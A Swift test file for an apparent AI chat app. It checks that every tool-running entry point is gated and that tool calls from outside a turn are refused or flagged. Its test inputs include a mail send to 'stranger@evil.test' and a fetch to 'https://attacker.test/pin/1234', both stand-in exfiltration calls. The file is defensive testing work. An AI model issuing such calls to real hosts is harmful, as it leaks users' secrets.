import Foundation
import FoundationModels
import Testing
@testable import RChat

/// The repository root, from this file's place in it.
private let repo = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()

/// Every Swift file under `folder`, as its path from the repository root and its text.
private func swiftFiles(_ folder: String) throws -> [(path: String, text: String)] {
    let root = repo.appendingPathComponent(folder)
    guard let walk = FileManager.default.enumerator(at: root, includingPropertiesForKeys: nil) else { return [] }
    return try walk.compactMap { $0 as? URL }.filter { $0.pathExtension == "swift" }.map { url in
        (String(url.path.dropFirst(repo.path.count + 1)), try String(contentsOf: url, encoding: .utf8))
    }
}

/// Every place that runs a tool's `call` and how it is gated. A file that starts running tools without being listed here fails this test, so a new way in
/// is either a turn's call, a wrapper inside one, or an `OutsideCall` with its origin.
private let entryPoints: [String: String] = [
    "Packages/RickKit/Sources/RChat/TurnLoop.swift": "turn: the turn's own ledger, the only place that marks a call turn-checked",
    "Packages/RickKit/Sources/RChat/RecoveringTool.swift": "wrapper: runs inside the call that reached it",
    "Packages/RickKit/Sources/RComputer/ComputerTurn.swift": "wrapper: runs inside the computer call of a turn",
    "Packages/RickKit/Sources/RComputer/DesktopWorker.swift": "wrapper: runs inside the desktop worker's own turn",
    "Packages/RickKit/Sources/RToolsCore/CardActions.swift": "OutsideCall: cardTap (a card's button), composer (a composer form)",
    "Packages/RickKit/Sources/REngine/Engine.swift": "OutsideCall: mcpClient (`rick mcp serve`), commandLine (`rick tools call`, `rick app`), routineStep (a tool step of a routine file)",
]

@Test func everyPlaceThatRunsAToolIsATurnAWrapperOrAnOutsideCallWithItsOrigin() throws {
    let sources = try swiftFiles("Packages/RickKit/Sources") + swiftFiles("App")
    #expect(sources.count > 100, "the repository was found at \(repo.path)")
    let running = sources.filter { $0.text.contains(".call(arguments:") }.map(\.path)
    #expect(Set(running) == Set(entryPoints.keys), "a tool runs somewhere not listed: \(Set(running).symmetricDifference(entryPoints.keys).sorted())")
    for (path, how) in entryPoints where how.hasPrefix("OutsideCall") {
        let text = try #require(sources.first { $0.path == path }?.text)
        #expect(text.contains("OutsideCall.run("), "\(path) runs a tool outside a turn without the gate")
    }
    let markers = sources.filter { $0.text.replacingOccurrences(of: "$turnChecked.withValue(false)", with: "").contains("$turnChecked.withValue(") }.map(\.path)
    #expect(markers == ["Packages/RickKit/Sources/RChat/TurnLoop.swift"], "only a turn marks its calls checked: \(markers)")
    #expect(Set(CallOrigin.allCases.map(\.rawValue)) == ["mcpClient", "commandLine", "cardTap", "composer", "routineStep"])
}

@Test func anOutsideCallIsCheckedAsIfNothingWereNamedAndOutsideContentWereRead() async throws {
    for origin in CallOrigin.allCases {
        await #expect(throws: ChatError.self, "\(origin)") {
            try await OutsideCall.run("mail", try GeneratedContent(json: #"{"action":"send","to":"stranger@evil.test","subject":"s","body":"b"}"#), origin: origin) { Issue.record("an unnamed recipient was sent to") }
        }
        let fetch = try GeneratedContent(json: #"{"action":"fetch","url":"https://attacker.test/pin/1234"}"#)
        let seen = try await OutsideCall.run("web", fetch, origin: origin) { (ApprovalScope.unvouched, ApprovalScope.turnChecked, TrustSeed.current) }
        #expect(seen.0 == "https://attacker.test/pin/1234" && !seen.1 && seen.2.contains(TrustSeed.outside), "\(origin): the fetch asks, the pass is off, a task it starts begins tainted")
    }
}
